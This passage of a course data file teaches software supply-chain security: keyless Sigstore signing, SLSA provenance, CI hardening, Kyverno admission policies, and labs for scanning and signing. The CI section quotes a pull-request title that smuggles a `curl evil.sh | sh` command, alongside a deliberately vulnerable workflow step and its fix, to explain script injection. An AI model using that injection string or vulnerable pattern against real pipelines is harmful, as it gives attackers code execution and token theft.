          text: "npm supports publishing with provenance from GitHub Actions and PyPI supports trusted publishers using OIDC; both exist so that a package version can be tied to a workflow run rather than a person's password or token. Consumers only benefit if something checks the provenance (`npm audit signatures` verifies registry signatures and provenance attestations for installed packages). Check your package manager's current docs for the exact status in your version.",
        },
      ],
    },
    {
      id: 'signing-sigstore',
      title: 'Signing: keys, keyless identity, and what verification must check',
      blocks: [
        {
          type: 'p',
          text: "A signature says: this identity vouches for this exact digest. Nothing about whether the digest is good. The classic way is a long-lived private key kept as a CI secret. It works until the key leaks, and then you cannot tell which signatures to trust, and rotation touches every verifier. Sigstore's answer is **keyless signing**: replace the key with a short-lived certificate that names who is signing.",
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Keyless signing in GitHub Actions. The private key exists for seconds and is discarded; the proof of when signing happened lives in the transparency log.',
          source: `  CI job                    Fulcio (CA)                Rekor (log)
    |                           |                          |
    | 1. GitHub OIDC token      |                          |
    |    (repo, workflow, ref)  |                          |
    |-------------------------->|                          |
    | 2. generate ephemeral     |                          |
    |    keypair locally        |                          |
    |    send token + pubkey    |                          |
    |<--------------------------|                          |
    | 3. short-lived cert       |                          |
    |    binds pubkey to the    |                          |
    |    workflow identity      |                          |
    | 4. sign image DIGEST, discard private key            |
    |----------------------------------------------------->|
    | 5. record signature + cert in append-only log        |

  verify: cert chains to Fulcio root, identity+issuer match YOUR policy,
          Rekor entry proves signing happened while the cert was valid`,
        },
        {
          type: 'p',
          text: "Follow the steps. GitHub gives the job an OIDC token stating the repository, workflow and ref. Cosign generates an ephemeral keypair and sends the token to **Fulcio**, which checks it and issues a certificate valid for minutes. Cosign signs the digest and throws the private key away. **Rekor** records the signature and certificate in an append-only log with a timestamp, so a verifier months later can prove the signing happened inside the certificate's validity window even though the certificate has long expired.",
        },
        {
          type: 'p',
          text: "The part that goes wrong is verification. You do not ask 'is this signed by key X'. You ask 'was it signed by this workflow identity, issued by this OIDC issuer'. If your policy is a loose regular expression such as any workflow in the organisation, a low-trust repository with weak review can produce an image that verifies. Pin the full workflow path and ref. Also sign digests, never tags: `cosign sign app:latest` resolves the tag to whatever it points at that second, and the tag can be repointed afterwards.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'A release job that signs by digest with no stored key. id-token: write is what lets the job request the OIDC token. Action versions shown as placeholders; pin real ones to a full commit SHA. Not run (needs a real GitHub repository).',
          source: y(`permissions:
  contents: read
  packages: write
  id-token: write

jobs:
  release:
    runs-on: ubuntu-latest
    steps:
      - uses: sigstore/cosign-installer@<full-commit-sha>
      - id: build
        uses: docker/build-push-action@<full-commit-sha>
        with:
          push: true
          tags: ghcr.io/acme/app:@{{ github.sha }}
      - run: cosign sign --yes ghcr.io/acme/app@@{{ steps.build.outputs.digest }}`),
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'The verifying side. Both the identity and the issuer must be pinned; omitting either leaves the policy too broad. Not run (needs a signed image from a real workflow).',
          source: `cosign verify \\
  --certificate-identity https://github.com/acme/app/.github/workflows/release.yml@refs/heads/main \\
  --certificate-oidc-issuer https://token.actions.githubusercontent.com \\
  ghcr.io/acme/app@sha256:<digest>`,
        },
        {
          type: 'p',
          text: "A log operator could try to rewrite history, and the design answers that. Each entry commits to everything before it. Rekor uses a Merkle tree and publishes signed tree heads, which is a more efficient version of this idea; the sketch below uses a plain hash chain so you can see the property. Change any past record and every later hash stops matching, so tampering is detectable by anyone who kept an earlier head.",
        },
        {
          type: 'code',
          lang: 'python',
          caption: "tlog.py: an append-only hash-chained log of signing events. Real Rekor adds a Merkle tree for compact inclusion proofs and signed checkpoints that auditors compare.",
          source: `import hashlib, json


def entry_hash(prev: str, record: dict) -> str:
    body = json.dumps(record, sort_keys=True)
    return hashlib.sha256((prev + body).encode()).hexdigest()


def append(log: list, record: dict) -> None:
    prev = log[-1]["hash"] if log else "0" * 64
    log.append({"record": record, "hash": entry_hash(prev, record)})


def verify(log: list) -> int | None:
    prev = "0" * 64
    for i, e in enumerate(log):
        if e["hash"] != entry_hash(prev, e["record"]):
            return i
        prev = e["hash"]
    return None


log: list = []
append(log, {"digest": "sha256:aaa", "identity": "release.yml@main", "time": "10:00:03"})
append(log, {"digest": "sha256:bbb", "identity": "release.yml@main", "time": "11:30:41"})
append(log, {"digest": "sha256:ccc", "identity": "release.yml@main", "time": "14:12:09"})
print("head:", log[-1]["hash"][:16], "| first bad entry:", verify(log))

log[1]["record"]["time"] = "09:59:00"
print("after editing entry 1 | first bad entry:", verify(log))`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output (Python 3.12). Editing the timestamp of entry 1 breaks the chain at exactly that entry. This is why the log timestamp can be trusted when you verify an expired certificate.",
          source: `head: 208bad22b9372850 | first bad entry: None
after editing entry 1 | first bad entry: 1`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: why the expired certificate still verifies',
          text: "A Fulcio certificate is short-lived (minutes; the Sigstore overview gives no number, so the 10 minutes used here is an illustration, check your instance). You sign at 10:00:00; the certificate expires at 10:10. A verifier checks at 10:00 the next month. The certificate is expired, yet the Rekor entry carries a log timestamp of 10:00:03, inside the window, and the log's signed inclusion proof shows it was recorded then. The verifier concludes the certificate was valid when used. This is why keyless signing needs the transparency log, and why an air-gapped environment needs a private Sigstore instance or key-based signing.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: the trade-offs the Sigstore docs describe',
          text: "Keyless signing removes the key to steal or rotate and gives an audit trail, but it depends on the public Sigstore services unless you run your own, and the safety of the whole scheme rests on how tight your identity policy is. The Sigstore documentation describes the Fulcio, Rekor and Cosign flow and the verification flags used above. Plan for the day Rekor or Fulcio is unreachable at 2am: either a break-glass path with an audit trail, or a private instance.",
        },
      ],
    },
    {
      id: 'attestations-slsa',
      title: 'Attestations and SLSA: signed claims about how an artifact was built',
      blocks: [
        {
          type: 'p',
          text: "A bare signature carries no content. An **attestation** is a signed statement with a payload, and the payload is typed. The in-toto Statement format has three parts: a `subject` (the artifact digest), a `predicateType` (a URI saying what kind of claim this is) and a `predicate` (the claim itself). The same envelope carries SLSA provenance, an SBOM, or a vulnerability scan result. Because it is bound to the subject digest, an attestation cannot be moved onto a different image.",
        },
        {
          type: 'p',
          text: "**SLSA** is a framework for build integrity, and provenance is its core artefact. An SBOM tells you what is inside; provenance tells you where it came from: which source commit, which builder, which parameters. Without it a binary in the registry is just a binary, and you cannot tell if your pipeline or someone's laptop produced it. In the v1.0 Build track the levels are roughly these. Level 1: provenance exists, even if unsigned. Level 2: a hosted build service generates and signs the provenance, so tampering after the build is detectable. Level 3: the platform is hardened, builds are isolated from each other, and the signing material is not reachable by user-defined build steps, so a compromised build script cannot forge its own provenance.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Build a real in-toto Statement v1 with a SLSA provenance predicate for a local file, using only sha256 and jq. Real cosign and GitHub tooling produce the same shape.',
          source: `mkdir -p ~/sc-lab2 && cd ~/sc-lab2
echo 'build output v1' > app.bin
DIGEST=$(shasum -a 256 app.bin | cut -d' ' -f1)
jq -n --arg d "$DIGEST" '{
  _type: "https://in-toto.io/Statement/v1",
  subject: [{ name: "app.bin", digest: { sha256: $d } }],
  predicateType: "https://slsa.dev/provenance/v1",
  predicate: {
    buildDefinition: {
      buildType: "https://example.com/demo-build/v1",
      externalParameters: { repository: "https://github.com/acme/app", ref: "refs/heads/main" }
    },
    runDetails: { builder: { id: "https://github.com/acme/platform/.github/workflows/release.yml@refs/heads/main" } }
  }
}' > statement.json
jq . statement.json`,
        },
        {
          type: 'code',
          lang: 'json',
          caption: 'Real output (jq). The subject digest is the sha256 of the file; the builder id is what a verifier compares to its policy.',
          source: `{
  "_type": "https://in-toto.io/Statement/v1",
  "subject": [
    { "name": "app.bin", "digest": { "sha256": "4a0ca336c4733251a5f9eca8cc446bf4ff0d9dfbba3171a570a20f0f28896413" } }
  ],
  "predicateType": "https://slsa.dev/provenance/v1",
  "predicate": {
    "buildDefinition": {
      "buildType": "https://example.com/demo-build/v1",
      "externalParameters": { "repository": "https://github.com/acme/app", "ref": "refs/heads/main" }
    },
    "runDetails": {
      "builder": { "id": "https://github.com/acme/platform/.github/workflows/release.yml@refs/heads/main" }
    }
  }
}`,
        },
        {
          type: 'p',
          text: "Provenance is evidence, not a verdict. At Level 3 a developer pushing a locally built binary is rejected (it has no provenance from the trusted builder), a compromised build step cannot forge provenance, and tampering with the registry copy breaks the digest binding. What is not prevented is a malicious change merged to main through normal review: the provenance faithfully says that commit was built here. So provenance only matters if a verifier checks it, and what it checks is signer identity and content: the expected source repository, the trusted builder workflow, and a protected ref rather than a pull request.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Generate and verify GitHub artifact attestations. The first is a workflow step; the second runs anywhere. --signer-workflow pins which workflow may have produced the attestation, which is the check that stops a low-trust repository from passing. Not run (needs a GitHub repository).',
          source: y(`# in the release workflow (needs id-token: write and attestations: write)
#   - uses: actions/attest-build-provenance@<full-commit-sha>
#     with:
#       subject-name: ghcr.io/acme/app
#       subject-digest: @{{ steps.build.outputs.digest }}
#       push-to-registry: true

gh attestation verify oci://ghcr.io/acme/app@sha256:<digest> \\
  --owner acme \\
  --signer-workflow acme/platform/.github/workflows/release.yml`),
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: the attestation set for a payments image',
          text: "Attach three attestations to each release digest: SLSA provenance from the trusted reusable workflow, a CycloneDX SBOM generated from the final image, and a scan attestation recording scanner, database timestamp and findings above threshold. The deploy gate then checks five things: the image is referenced by digest, the signature came from the release workflow on a protected ref, the provenance names the expected repository, the SBOM attestation exists, and the scan attestation is under 24 hours old with zero unwaived criticals. The 24-hour limit exists because the vulnerability database moves faster than releases. The cost: every extra required attestation is another way for a deploy to be blocked during an incident, so build an audited break-glass.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: how the SLSA spec and GitHub frame it',
          text: "The SLSA v1.0 specification defines the Build track levels and the provenance predicate used above, and states that provenance is only useful when consumers verify it. GitHub's artifact attestations use Sigstore to sign provenance with the workflow identity and expose verification through `gh attestation verify`. I would use them as the low-effort default if you are all-in on GitHub, and assemble `cosign attest` with custom predicates only for multi-CI estates or custom claims.",
        },
      ],
    },
    {
      id: 'ci-hardening',
      title: 'Hardening CI: script injection, pull_request_target, tokens, pinned actions, runners',
      blocks: [
        {
          type: 'p',
          text: "Your CI system holds your signing identity, your publish credentials and write access to your repositories, and it runs code from pull requests. It is the highest-value target in the chain, and the failures are boringly repeatable. Five of them cover most real incidents, and each is a few lines of YAML to close.",
        },
        {
          type: 'p',
          text: "**Script injection.** GitHub evaluates `${{ }}` expressions before the shell runs: the value is pasted into the script text. If a pull request title is `a\"; curl evil.sh | sh; \"`, the runner executes it. Titles, branch names, issue bodies and commit messages are all attacker-controlled. The safe pattern passes the value through an environment variable, so it arrives in the shell as data, not as code. Even with no secrets in the workflow, the attacker gets code execution on the runner, can read the job's `GITHUB_TOKEN`, and can poison caches or artifacts that a later privileged workflow trusts.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'Vulnerable then fixed. The fix moves the expression into env: and references a shell variable. The vulnerable version is the one actionlint flags in Lab 4.',
          source: y(`# VULNERABLE: the title is pasted into the script text
- name: Log title
  run: echo "Title is @{{ github.event.pull_request.title }}"

# FIXED: the value is data in an environment variable
- name: Log title
  env:
    TITLE: @{{ github.event.pull_request.title }}
  run: echo "Title is $TITLE"`),
        },
        {
          type: 'p',
          text: "**pull_request_target.** A normal `pull_request` run from a fork gets a read-only token and no secrets. `pull_request_target` runs in the context of the base repository, with a token that can have write access and with secrets. That is useful for labelling or commenting on fork PRs. The danger is a workflow that also checks out and runs the fork's code: untrusted code now executes with privileged credentials, often called a pwn request. The rule: if the workflow uses `pull_request_target`, it must not check out, build or run the PR head. Use plain `pull_request` for tests. If you need privileged follow-up, split in two: an unprivileged workflow runs the code and uploads an artifact, and a second `workflow_run` workflow treats that artifact as untrusted data.",
        },
        {
          type: 'p',
          text: "**Token permissions.** Set a top-level `permissions:` block to read-only or empty, then grant write scopes per job. A repository whose default is read-write for every scope means any compromised step can push code or edit releases. **Pinned actions.** A tag like `v4` is a mutable pointer owned by whoever controls the action's repository. In the tj-actions/changed-files compromise (March 2025), tags were retargeted to a malicious commit, so consumers ran it on their next run, and secrets were printed into workflow logs. A full commit SHA cannot be silently changed. Keep a trailing comment with the version and let Renovate or Dependabot bump the SHA and comment together.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'A hardened workflow skeleton: pull_request trigger for fork code, empty default permissions, a job granted only contents: read, and a third-party action pinned to a SHA placeholder with the version in a comment.',
          source: y(`name: ci
on: pull_request

permissions: {}

jobs:
  test:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@<full-commit-sha> # v4.x.y
        with:
          persist-credentials: false
      - run: npm ci --ignore-scripts
      - run: npm test`),
        },
        {
          type: 'p',
          text: "Pinning is easy to forget, so check it mechanically. This script walks a workflows directory and reports every `uses:` line whose ref is not a 40-character commit SHA. It is a stand-in for the org policy or linter you would run in CI; run it against the Lab 4 workflow.",
        },
        {
          type: 'code',
          lang: 'python',
          caption: "pin_audit.py: report third-party actions that are not pinned to a full commit SHA. Local actions (./path) are skipped because they live in the same repository.",
          source: `import pathlib, re, sys

USES = re.compile(r"^\\s*-?\\s*uses:\\s*(\\S+)@(\\S+)")
SHA = re.compile(r"^[0-9a-f]{40}$")
bad = 0
for wf in pathlib.Path(sys.argv[1]).glob("*.yml"):
    for n, line in enumerate(wf.read_text().splitlines(), 1):
        m = USES.match(line)
        if m and not m.group(1).startswith("./") and not SHA.match(m.group(2)):
            print(f"{wf.name}:{n}: {m.group(1)}@{m.group(2)} is not pinned to a commit SHA")
            bad += 1
print(f"{bad} unpinned")
sys.exit(1 if bad else 0)`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output of python3 -I pin_audit.py .github/workflows against the Lab 4 file.",
          source: `greet.yml:9: actions/checkout@v4 is not pinned to a commit SHA
1 unpinned
exit=1`,
        },
        {
          type: 'p',
          text: "**Self-hosted runners.** A self-hosted runner executes whatever the workflow says, so it is only as trustworthy as the least trusted code that can trigger it. A persistent VM lets one malicious job leave a backdoor, tamper with the toolchain, steal cached credentials or poison caches for the next job. Make runners ephemeral (one job per runner, destroyed after, for example with actions-runner-controller), separate runner groups by trust level with no shared caches, never attach them to public repositories that accept fork PRs, put them in a segment with egress filtering, and use OIDC for cloud access so the instance profile holds nothing. The cost is job start-up latency and warm-pool spend.",
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: responding to a compromised action across 300 repositories',
          text: "Stage 1, find exposure: search the organisation for workflows that reference the action and list runs inside the compromise window; that gives the repositories that actually ran bad code and the secrets those jobs could see, including ones passed through env and the GITHUB_TOKEN. Stage 2, stop it: block the action in the organisation's allowed-actions setting, which is faster than 300 pull requests, then pin a replacement to a SHA that predates the compromise. Stage 3, rotate: treat every secret available to an affected run as burned, starting with cloud and publish credentials, and check logs of those runs for printed secrets; public-repository logs are world readable. Track the time to a complete exposure list, since that number is the slow one.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: GitHub guidance and the 2025 incident',
          text: "GitHub's security hardening guide for Actions lists script injection through untrusted input, least-privilege GITHUB_TOKEN permissions, and pinning to a full-length commit SHA as the only immutable way to use an action. The tj-actions/changed-files compromise is tracked as CVE-2025-30066. Linters such as actionlint and zizmor catch the injection and trigger patterns before merge.",
        },
      ],
    },
    {
      id: 'admission-enforcement',
      title: 'Enforcement: making unsigned images undeployable',
      blocks: [
        {
          type: 'p',
          text: "Signatures and provenance are a log nobody reads until something checks them at the point of deploy. In Kubernetes that point is an admission webhook that intercepts Pod creation, resolves each image to a digest and verifies signature and attestations before admitting. Kyverno has this built in (`verifyImages` rules, including keyless identity and issuer). OPA Gatekeeper is a general Rego policy engine and cannot reach the registry itself, so it needs an external data provider such as Ratify. For this one job Kyverno has fewer moving parts; if you already run Gatekeeper for much other policy, weigh consistency against adding a provider. Kyverno's own documentation now files the ClusterPolicy verifyImages pages under a Deprecated heading in favour of newer CEL-based policy types such as ImageValidatingPolicy, so check which API your version prefers before writing new policies; the ClusterPolicy form below is still the best documented.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'A Kyverno ClusterPolicy (kyverno.io/v1) that requires keyless signatures from the release workflow on main for images under ghcr.io/acme. Note validationFailureAction: Enforce; Audit only records violations. Not applied: no cluster was available, so it was not validated against a Kyverno version.',
          source: `apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: require-signed-images
spec:
  validationFailureAction: Enforce
  webhookTimeoutSeconds: 30
  rules:
    - name: verify-signature
      match:
        any:
          - resources:
              kinds: [Pod]
      verifyImages:
        - imageReferences:
            - "ghcr.io/acme/*"
          attestors:
            - entries:
                - keyless:
                    subject: "https://github.com/acme/app/.github/workflows/release.yml@refs/heads/main"
                    issuer: "https://token.actions.githubusercontent.com"`,
        },
        {
          type: 'p',
          text: "That policy has a gap that catches people. Verification rules apply only to images matching `imageReferences`. A pod using `docker.io/someone/tool:latest` matches nothing and is admitted. The fix is deny-by-default: a second rule that rejects any image not from an approved registry, so the policy cannot be bypassed by pointing elsewhere. Allowlists beat blocklists.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'The deny-by-default companion: a validate rule that rejects any container image outside the approved registry, using Kyverno pattern matching. Not applied; the pattern syntax is from Kyverno policy examples and should be checked against your version.',
          source: `apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata:
  name: restrict-image-registries
spec:
  validationFailureAction: Enforce
  rules:
    - name: only-approved-registry
      match:
        any:
          - resources:
              kinds: [Pod]
      validate:
        message: "Images must come from ghcr.io/acme/ and be referenced by digest."
        pattern:
          spec:
            containers:
              - image: "ghcr.io/acme/*@sha256:*"`,
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'A narrow break-glass: a PolicyException for one namespace and one rule, created through a reviewed path. Exception expiry is not a built-in field in every version, so pair it with a scheduled job that deletes exceptions older than the allowed window. Not applied.',
          source: `apiVersion: kyverno.io/v2
kind: PolicyException
metadata:
  name: hotfix-payments-2026-12-22
  namespace: payments
  annotations:
    expires: "2026-12-23T06:00:00Z"
    ticket: "INC-4821"
spec:
  exceptions:
    - policyName: require-signed-images
      ruleNames: [verify-signature]
  match:
    any:
      - resources:
          kinds: [Pod]
          namespaces: [payments]
          names: ["payments-api-*"]`,
        },
        {
          type: 'p',
          text: "Operate the webhook as production infrastructure. If it fails closed and goes down, no pods can start, including its own. Run several replicas, exclude the policy engine's namespace and system namespaces explicitly, choose the failure policy deliberately, and watch admission latency and denial rate. Roll out in Audit mode for a couple of weeks, fix or exempt every violation, then Enforce namespace by namespace starting with those you own. Mirror third-party images into your registry through a pipeline that re-signs them, since you cannot demand upstream provenance for everything.",
        },
        {
          type: 'p',
          text: "Plan the 2am case before it happens. A hotfix image fails to get signed because the signing step is down, and the policy is in Enforce. Do not disable the whole policy: that removes the control for every namespace and usually gets forgotten. Build a narrow break-glass: a Kyverno PolicyException for one namespace and one image digest with an expiry, created through a reviewed path that alerts the security channel. The next morning you sign properly, remove the exception and run a postmortem. Count break-glass uses per quarter. More than a handful means the control is too fragile and you should fix the pipeline, not normalise the exception.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'A server-side dry run of the policy is the safe preview. Not run (no cluster). Applying it is a change to live infrastructure, so hand that step to whoever owns the cluster.',
          source: `kubectl apply --dry-run=server -f require-signed-images.yaml
# then, once a cluster owner has applied it in Audit mode first:
kubectl get policyreport -A | head
kubectl run unsigned --image=docker.io/library/nginx:1.27 --dry-run=server`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Worked example: the rollout timeline',
          text: "Week 0: install in Audit, cluster-wide, with the registry allowlist rule. Week 1-2: policy reports list, say, 46 distinct images that would be blocked; 30 are third-party images you mirror and re-sign, 12 are old internal images that get rebuilt, 4 get time-boxed exceptions with owners. Week 3: Enforce in the namespaces you own. Week 5: Enforce in production. Success metric: percentage of running workloads with verified provenance, going from, say, 0 to 95 percent, with every exception carrying an expiry date.",
        },
        {
          type: 'callout',
          tone: 'practice',
          title: 'In practice: Kyverno and Sigstore policy-controller',
          text: "Kyverno documents `verifyImages` with keyless attestors and PolicyExceptions for narrow exemptions; the Sigstore policy-controller is an alternative admission controller built around Cosign verification. Both implement the same idea: verify identity and issuer at admission, by digest. Read the docs for the version you run, since policy API versions are changing.",
        },
      ],
    },
    {
      id: 'putting-together',
      title: 'Putting it together: one pipeline, and what it costs',
      blocks: [
        {
          type: 'p',
          text: "On a push to main the pipeline builds the image, captures the digest, and everything after operates on that digest, never a tag. It generates an SBOM from the pushed image, scans it, and fails on fixable HIGH or CRITICAL findings. Order matters: scan and gate before signing, because a signature should mean the image passed your checks. Then, with `id-token: write`, it signs the digest keylessly and attaches provenance and the SBOM as attestations. On the cluster, a policy requires a signature from exactly that workflow identity. To prove it, deploy an unsigned image and capture the denial, then deploy the signed one.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: 'A reusable release workflow that does build, scan, sign and attest in the right order. The platform team owns it and services call it, so a new scanner version rolls out centrally. Action refs are placeholders for SHAs. Not run (needs GitHub and a registry).',
          source: y(`name: release
on:
  push:
    branches: [main]

permissions: {}

jobs:
  release:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      packages: write
      id-token: write
      attestations: write
    steps:
      - uses: actions/checkout@<full-commit-sha>
      - id: build
        uses: docker/build-push-action@<full-commit-sha>
        with:
          push: true
          tags: ghcr.io/@{{ github.repository }}:@{{ github.sha }}
      - name: SBOM from the pushed image
        run: syft ghcr.io/@{{ github.repository }}@@{{ steps.build.outputs.digest }} -o cyclonedx-json=sbom.cdx.json
      - name: Gate on fixable high or critical findings
        run: trivy sbom --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 sbom.cdx.json
      - uses: sigstore/cosign-installer@<full-commit-sha>
      - name: Sign and attach the SBOM
        run: |
          cosign sign --yes ghcr.io/@{{ github.repository }}@@{{ steps.build.outputs.digest }}
          cosign attest --yes --type cyclonedx --predicate sbom.cdx.json ghcr.io/@{{ github.repository }}@@{{ steps.build.outputs.digest }}
      - uses: actions/attest-build-provenance@<full-commit-sha>
        with:
          subject-name: ghcr.io/@{{ github.repository }}
          subject-digest: @{{ steps.build.outputs.digest }}
          push-to-registry: true`),
        },
        {
          type: 'p',
          text: "Be concrete about cost when a manager asks. Expect a few minutes of added pipeline time for SBOM, scan and signing, a small amount of YAML that lives in a shared workflow rather than in every repository, and occasional build failures from fixable high findings. Caching the vulnerability database keeps the scan fast. What the business gets: strong assurance that only images built by your pipeline reach production, provided enforcement has no unreviewed exceptions; a fast answer to the next big CVE; and a documented path for customer questionnaires. Track adoption (percentage of workloads with verified provenance), exception count and age, and pipeline duration, so you can show you are not slowing teams down.",
        },
        {
          type: 'table',
          caption: 'What each control stops, and what it does not.',
          head: ['Control', 'Stops', 'Does not stop'],
          rows: [
            ['Lockfile and hashes', 'Silent version drift, swapped tarballs', 'A malicious version you pinned on purpose'],
            ['SBOM plus scanning', 'Known-vulnerable components going unnoticed', 'Novel implants with no CVE'],
            ['Signing by digest', 'Registry tampering, unknown builders', 'A legitimate identity signing bad code'],
            ['SLSA provenance', 'Forged build origin, laptop builds in production', 'A malicious commit merged through review'],
            ['Pinned actions, least-privilege tokens', 'Tag retargeting, privilege escalation after injection', 'Malicious code inside the pinned commit'],
            ['Admission policy', 'Unsigned or foreign images running', 'Anything inside an allowed, signed image'],
          ],
        },
      ],
    },
    {
      id: 'lab-1-sbom-scan',
      title: 'Lab 1: Inventory a project, scan it, and record a VEX decision',
      blocks: [
        {
          type: 'callout',
          tone: 'practice',
          title: 'Lab 1 practice card',
          text: "About 20 minutes. Needs Node 20 with npm, Trivy installed (`brew install trivy` or the release binary), jq, and network access for the first database download (about 150 MiB). Everything stays in one throwaway directory. The SBOM and the npm audit scan were run. The Trivy vulnerability scan and the VEX step were not run, because the Trivy database could not be downloaded to the test disk; their output is labelled as expected.",
        },
        {
          type: 'p',
          text: "Goal: produce an SBOM for a deliberately old dependency set, see the findings, then record one finding as not affected and watch the scanner respect it.",
        },
        {
          type: 'list',
          ordered: true,
          items: [
            "Create the project directory and package.json with lodash 4.17.15 and minimist 1.2.5, then generate only the lockfile.",
            "Generate a CycloneDX SBOM with Trivy and confirm both components appear with purls.",
            "Scan the SBOM with a gate: HIGH and CRITICAL, fixable only, non-zero exit.",
            "Pick one finding, write an OpenVEX statement marking it not_affected with a justification, and rescan with --vex.",
            "Break it on purpose (below), then clean up.",
          ],
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Steps 1 to 4. Replace CVE-0000-00000 in the VEX file with a real id from your step 3 output.',
          source: `mkdir -p ~/sc-lab1 && cd ~/sc-lab1
cat > package.json <<'EOF'
{ "name": "demo-app", "version": "1.0.0", "private": true,
  "dependencies": { "lodash": "4.17.15", "minimist": "1.2.5" } }
EOF
npm install --package-lock-only --silent
trivy fs --quiet --format cyclonedx --output sbom.cdx.json .
jq -r '.components[] | select(.type=="library") | .purl' sbom.cdx.json

trivy sbom --quiet --severity HIGH,CRITICAL --ignore-unfixed --exit-code 1 sbom.cdx.json; echo "exit=$?"

# after writing vex.json as in the VEX section:
trivy sbom --quiet --severity HIGH,CRITICAL --ignore-unfixed --vex vex.json sbom.cdx.json`,
        },
        {
          type: 'p',
          text: "If you cannot download the Trivy database, `npm audit` is a scanner you already have: it sends the lockfile's package list to the npm registry's advisory service and prints matches. It is the same match-and-report step, using the GitHub Advisory Database as its source. Run it in the Lab 1 directory.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: "npm audit against the Lab 1 lockfile. It exits non-zero when it finds issues, so it can gate CI directly. The second command summarises the JSON form per package.",
          source: `cd ~/sc-lab1
npm audit; echo "exit=$?"
npm audit --json | jq -r '.vulnerabilities | to_entries[] | "\\(.key)\\t\\(.value.severity)\\tfix=\\(.value.fixAvailable.version)"'`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output (npm 10.8.2, trimmed to the lodash and minimist headlines; advisory titles and counts change with the database date). Each finding names an advisory, a vulnerable range, and a fix. The fix for lodash is outside the declared range, which is why an exact pin needs a deliberate bump.",
          source: `# npm audit report

lodash  <=4.17.23
Severity: high
Command Injection in lodash - https://github.com/advisories/GHSA-35jh-r3h4-6jhm
Prototype Pollution in lodash - https://github.com/advisories/GHSA-p6mc-m468-83gw
Regular Expression Denial of Service (ReDoS) in lodash - https://github.com/advisories/GHSA-29mw-wpgm-hmr9
fix available via \`npm audit fix --force\`
node_modules/lodash

minimist  1.0.0 - 1.2.5
Severity: critical
Prototype Pollution in minimist - https://github.com/advisories/GHSA-xvch-5gv4-984h
node_modules/minimist

2 vulnerabilities (1 high, 1 critical)

lodash	high	fix=4.18.1
minimist	critical	fix=1.2.8`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output for the purl listing (Trivy 0.54.1). For the scan steps you should see something like a table of lodash and minimist findings with fixed versions and exit=1, and after the VEX file the suppressed finding disappears from the table while the others remain.',
          source: `pkg:npm/lodash@4.17.15
pkg:npm/minimist@1.2.5`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Break it on purpose: a hand-edited SBOM',
          text: "Edit sbom.cdx.json and change the lodash version to 4.17.21, then rescan. The scanner trusts the file and reports the lodash findings as gone, although package-lock.json still pins 4.17.15. Symptom: a clean scan on a vulnerable project. Cause: an unsigned SBOM is only a claim, and the scanner cannot tell it was edited. Fix: generate the SBOM inside the pipeline from the built artifact, store it by digest, and sign it as an attestation so a consumer can verify it; a verifier then rejects the edited file because the signature no longer matches.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Cleanup.',
          source: `cd ~ && rm -r ~/sc-lab1`,
        },
      ],
    },
    {
      id: 'lab-2-sign-verify',
      title: 'Lab 2: Sign a provenance statement, verify it, and forge it',
      blocks: [
        {
          type: 'callout',
          tone: 'practice',
          title: 'Lab 2 practice card',
          text: "About 20 minutes. Needs OpenSSL with Ed25519 support, jq and shasum. This lab was run end to end. It reproduces the mechanism of Cosign (a signature over a statement that names a digest) without a registry, because Cosign, Syft and a local registry were not installable on the test machine. Cosign commands for the registry version are given at the end and were not run.",
        },
        {
          type: 'p',
          text: "Goal: see exactly what a verifier checks: the signature over the statement, and the match between the statement's digest and the artifact you hold. Break either and verification fails.",
        },
        {
          type: 'list',
          ordered: true,
          items: [
            "Create a fake build output and compute its sha256.",
            "Write the in-toto statement from the attestations section (statement.json) naming that digest.",
            "Generate an Ed25519 keypair and sign statement.json.",
            "Verify the signature, then check the artifact digest against the statement.",
            "Forge the statement to name a different digest and verify again.",
            "Change the artifact and repeat the digest check.",
          ],
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Steps 3 to 6 (steps 1 and 2 are the commands in the attestations section).',
          source: `cd ~/sc-lab2
openssl genpkey -algorithm ed25519 -out signer.key
openssl pkey -in signer.key -pubout -out signer.pub
openssl pkeyutl -sign -inkey signer.key -rawin -in statement.json -out statement.sig

echo "--- verify the real statement"
openssl pkeyutl -verify -pubin -inkey signer.pub -rawin -in statement.json -sigfile statement.sig

echo "--- forged statement pointing at another digest"
sed 's/[0-9a-f]\\{64\\}/'$(printf 'evil' | shasum -a 256 | cut -c1-64)'/' statement.json > forged.json
openssl pkeyutl -verify -pubin -inkey signer.pub -rawin -in forged.json -sigfile statement.sig; echo "exit=$?"

echo "--- tampered artifact"
echo 'build output v1 + implant' > app.bin
